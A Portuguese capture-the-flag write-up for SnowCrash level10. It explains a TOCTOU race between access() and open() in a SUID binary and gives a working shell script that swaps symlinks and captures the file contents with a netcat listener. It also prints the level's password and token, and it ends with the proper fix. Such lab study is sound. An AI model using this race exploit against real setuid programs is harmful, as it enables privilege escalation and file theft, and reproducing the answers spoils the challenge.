# SnowCrash — Level10 Walkthrough (Metodologia)

## Objetivo

Explorar uma **race condition (TOCTOU)** em um binário SUID que verifica o acesso a um arquivo com `access()` e depois o abre com `open()`, enviando o conteúdo por rede.

Conceitos:

- diferença entre `access()` (checa com o UID real) e `open()` (abre com o UID efetivo)
- janela de tempo entre verificação e uso (Time Of Check to Time Of Use)
- exploração via troca de symlink
- captura de dados por socket

---

## Reconhecimento

```bash
ls -la
```

```
-rwsr-sr-x+ 1 flag10  level10 10817 level10
-rw-------  1 flag10  flag10     26 token
```

Existe um binário SUID `flag10` e um `token` legível só pelo `flag10`.

```bash
./level10
```

```
./level10 file host
	sends file to host if you have access to it
```

```bash
strings ./level10
```

Trechos relevantes:

```
access
open
%s file host
Connecting to %s:6969 ..
```

O binário executa algo equivalente a:

```c
if (access(file, R_OK) == 0) {        // checado com UID real (level10)
    int fd = open(file, O_RDONLY);    // aberto com UID efetivo (flag10)
    // envia conteúdo para host:6969
}
```

---

## A vulnerabilidade

Entre o `access()` e o `open()` existe uma janela. Se trocarmos, nesse intervalo, um symlink que apontava para um arquivo legível (passa no `access()`) para o `token` (aberto pelo `flag10` no `open()`), o binário envia o conteúdo do token.

Condição de vitória:

- `access()` resolve o symlink → arquivo **nosso** (legível por level10) → passa
- `open()` resolve o symlink → **token** (aberto como flag10) → sucesso

---

## Exploração

O diretório de trabalho precisa ser **navegável pelo flag10** (permissão `o+x`), senão o `open()` falha com *"Damn. Unable to open file"*.

Listener na própria VM em `127.0.0.1:6969` (netcat OpenBSD → `nc -l 6969`, sem `-p`).

Script usado (`exploit.sh`):

```sh
D=/tmp/sc10run; rm -rf "$D"; mkdir -p "$D"; chmod 755 "$D"; cd "$D"
echo readable > good; chmod 644 good
BIN=/home/user/level10/level10
TOKEN=/home/user/level10/token

# listener em loop (banner + conteudo de cada conexao)
( for i in $(seq 1 8000); do nc -l 6969 >> cap.txt 2>/dev/null; done ) &

# swap de symlink entre o arquivo legivel e o token
( for i in $(seq 1 5000000); do ln -snf "$D/good" l; ln -snf "$TOKEN" l; done ) &

# loop de ataque
for i in $(seq 1 8000); do
  "$BIN" "$D/l" 127.0.0.1 >/dev/null 2>&1
  grep -aqE '^[A-Za-z0-9]{24,28}$' cap.txt && break
done

grep -aE '^[A-Za-z0-9]{24,28}$' cap.txt | grep -v '^readable$' | sort -u
```

Após algumas milhares de iterações, a race é vencida e o conteúdo do token é capturado:

```
woupa2yuojeeaaed06riuj63c
```

Esse é o **password do flag10**.

---

## Obtenção do token (getflag)

```bash
su flag10        # senha: woupa2yuojeeaaed06riuj63c
getflag
```

```
Check flag.Here is your token : feulo4b72j7edeahuete3no7c
```

> Nota: o `su` pede senha em terminal interativo. Durante a resolução automatizada foi usado um pequeno driver de `pty` em Python para alimentar a senha; na avaliação basta digitar no `su`.

---

## Token obtido

**Password do flag10:** `woupa2yuojeeaaed06riuj63c`
**Token (level11):** `feulo4b72j7edeahuete3no7c`

---

## Conceito aprendido

Verificações baseadas em **nome/caminho** (`access()`) não são atômicas com o uso real (`open()`). A correção é usar o descritor aberto uma única vez e checar permissões com `fstat()` / `O_NOFOLLOW`, nunca checar o caminho e reabrir depois.
